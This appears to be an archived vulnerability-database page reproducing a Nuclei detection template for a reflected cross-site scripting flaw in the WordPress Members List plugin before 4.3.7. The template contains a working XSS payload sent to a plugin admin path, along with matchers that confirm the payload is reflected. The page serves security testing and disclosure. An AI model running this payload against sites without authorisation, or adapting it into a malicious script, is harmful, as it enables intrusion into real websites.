---
title: 'members-list-xss: WordPress Members List <4.3.7 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Members List
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/members-list-xss.yaml
biupoc_url: https://poc.biu.life/ti/pEg8ZiXilKAGtqAvNe__H8eZaZz3_JK-HOk1UehB4Z2S9Eyqi5-eWmKbTUI06Xh5vG9rL80lvddRAdjagY0a-BeTh0gB5R1Wu2NMIkTjoKTpQgqK1PR5_Q
references:
- https://wpscan.com/vulnerability/d13f26f0-5d91-49d7-b514-1577d4247648/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/members-list/members-list-plugin-436-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2022/03/members-list-xss-4-3-7-d66aa537
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
---

# members-list-xss: WordPress Members List <4.3.7 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pEg8ZiXilKAGtqAvNe__H8eZaZz3_JK-HOk1UehB4Z2S9Eyqi5-eWmKbTUI06Xh5vG9rL80lvddRAdjagY0a-BeTh0gB5R1Wu2NMIkTjoKTpQgqK1PR5_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Members List
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Members List 4.3.7 does not sanitize and escape some parameters in various pages before outputting them back, leading to reflected cross-site scripting vulnerabilities.

## PoC

```yaml
id: members-list-xss

info:
  name: WordPress Members List <4.3.7 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress Members List 4.3.7 does not sanitize and escape some parameters in various pages before outputting them back, leading to reflected cross-site scripting vulnerabilities.
  reference:
    - https://wpscan.com/vulnerability/d13f26f0-5d91-49d7-b514-1577d4247648
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: wp,wordpress,wp-plugin,xss,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/members-list/admin/view/user.php?page=%22%3E%3Cimg%20src%20onerror=alert(document.domain)%20x'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><img src onerror=alert(document.domain) x'
          - "wrap tern-wrap"
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e1ff7473197e6768903e19b9bb0ebc0150fad33ebf7277801166c512e6ae0477022100d9d1b9edff6d42c6ea5c4ccaac48f5f91e6505524f40749a92b05c2af96a9458:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_members-list-xss-wordpress-members-list-4-3-7-cross-site-scripting.yaml`](../../pocs/2025/2025_members-list-xss-wordpress-members-list-4-3-7-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/members-list-xss.yaml
- https://wpscan.com/vulnerability/d13f26f0-5d91-49d7-b514-1577d4247648/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/members-list/members-list-plugin-436-reflected-cross-site-scripting
- https://seguridadwp.es/vulnerabilidades-wp/2022/03/members-list-xss-4-3-7-d66aa537
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.1.0
